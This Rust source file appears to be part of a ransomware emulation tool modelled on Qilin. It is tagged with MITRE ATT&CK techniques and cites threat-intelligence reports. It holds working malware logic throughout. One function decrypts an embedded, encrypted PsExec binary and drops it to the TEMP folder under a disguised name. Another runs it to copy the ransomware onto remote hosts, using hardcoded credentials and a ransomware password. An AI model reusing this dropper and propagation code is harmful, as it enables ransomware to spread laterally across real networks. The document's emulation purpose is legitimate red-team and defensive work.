use std::{env, fs};
use crate::logging::{log_error, log_info};
use crate::proc::exec_program;
use crate::discovery::get_temp_path;
use crate::encrypt::aes_decrypt;
use encryptliterals::{esl, encrypt_asset};

encrypt_asset!("ENC_PSEXEC", "assets\\psexec.exe", "61860abe1d52d612b039cb05d62d06fb50481537101c622b1b79fa500decb631");

/**
 * drop_malcolm:
 *      About:
 *          Decrypts and drops embedded PsExec.exe payload to disk as m41c01m.exe in the
 *          TEMP folder.
 *      Result:
 *          True on success, False otherwise.
 *      MITRE ATT&CK Techniques:
 *          T1140: Deobfuscate/Decode Files or Information
 *          T1027.009: Obfuscated Files or Information: Embedded Payloads
 *      CTI:
 *          https://www.hhs.gov/sites/default/files/qilin-threat-profile-tlpclear.pdf
 *          https://blog.talosintelligence.com/uncovering-qilin-attack-methods-exposed-through-multiple-cases/
 *          https://www.picussecurity.com/resource/blog/qilin-ransomware
 *          https://www.ahnlab.com/en/contents/content-center/35984
 */
pub fn drop_malcolm() -> bool {
    let temppath = get_temp_path();
    if !temppath.is_empty() {
        let tempma = format!("{}", esl!("\\m41c01m.exe"));
        let pse_path = temppath + &tempma;
        let ex_buf = std::path::Path::new(&pse_path);

        // Decrypt embedded PsExec bytes
        let key = [
            0x61,0x86,0x0a,0xbe,0x1d,0x52,0xd6,0x12,
            0xb0,0x39,0xcb,0x05,0xd6,0x2d,0x06,0xfb,
            0x50,0x48,0x15,0x37,0x10,0x1c,0x62,0x2b,
            0x1b,0x79,0xfa,0x50,0x0d,0xec,0xb6,0x31
        ];
        let asset_bytes = match aes_decrypt(ENC_PSEXEC.to_vec(), key) {
            Ok(b) => b,
            Err(e) => {
                log_error(format!("{}{:?}", esl!("Unable to decrypt psexec asset bytes: "), e));
                return false;
            }
        };
        log_info(format!("{}{:?}", esl!("Writing psexec to temp dir: "), pse_path));
        return match fs::write(ex_buf, asset_bytes) {
            Ok(_) => { true },
            Err(e) => {
                log_error(format!("{}{:?}", esl!("Unable to write psexec in temp dir. Output: "), e));
                false
            }
        };
    } else {
        log_error(String::from(esl!("Unable to get value of temp environment variable. See logs for more errors.")));
        return false;
    }
}

/**
 * remote_prop:
 *      About:
 *          Propagates to specified target using the dropped PsExec.exe payload.
 *      Result:
 *          Propagation on success.
 *      MITRE ATT&CK Techniques:
 *          T1543.003: Create or Modify System Process: Windows Service
 *          T1021.002: Remote Services: SMB/Windows Admin Shares
 *          T1569.002: System Services: Service Execution
 *          T1570: Lateral Tool Transfer
 *      CTI:
 *          https://www.hhs.gov/sites/default/files/qilin-threat-profile-tlpclear.pdf
 *          https://blog.talosintelligence.com/uncovering-qilin-attack-methods-exposed-through-multiple-cases/
 *          https://www.picussecurity.com/resource/blog/qilin-ransomware
 *          https://www.ahnlab.com/en/contents/content-center/35984
 */
pub fn remote_prop(location: &str) {
    let temppath = get_temp_path();
    if !temppath.is_empty() {
        let bin_path = match env::current_exe() {
            Ok(dir) => {
                log_info(format!("{}{:?}", esl!("Got location of binary successfully: "), dir)); 
                dir 
            },
            Err(e) => {
                log_error(format!("{}{:?}", esl!("Unable to resolve current location of Qilin for propagation. Error output: "), e));
                return;
            }
        };
        let bin_path = bin_path.to_string_lossy();
        let temp_progname = format!("{}", esl!("\\m41c01m.exe"));
        let pse_path = temppath + &temp_progname;
        let exec_args: String = format!("{}{}{}{}{}", esl!("-accepteula \\\\"), location, esl!(" -c -f -h -d -i -u islanublar\\esattler -p Pixel-Sunset "), &bin_path, esl!(" --pw PLEASEEEEE!!!!!! --spread false"));
        match exec_program(&pse_path, &exec_args) {
            Ok(o) => {
                log_info(format!("{}{:?}", esl!("Infected "), location));
                o
            },
            Err(e) => {
                log_error(format!("{}{:?}{}{:?}", esl!("Error encountered while propagating to host(s) "), location, esl!(". Encountered error: "), e));
                return;
            }
        };
    }
    else {
        log_error(String::from(esl!("Unable to get value of temp environment variable. See logs for more errors.")));
    }
}
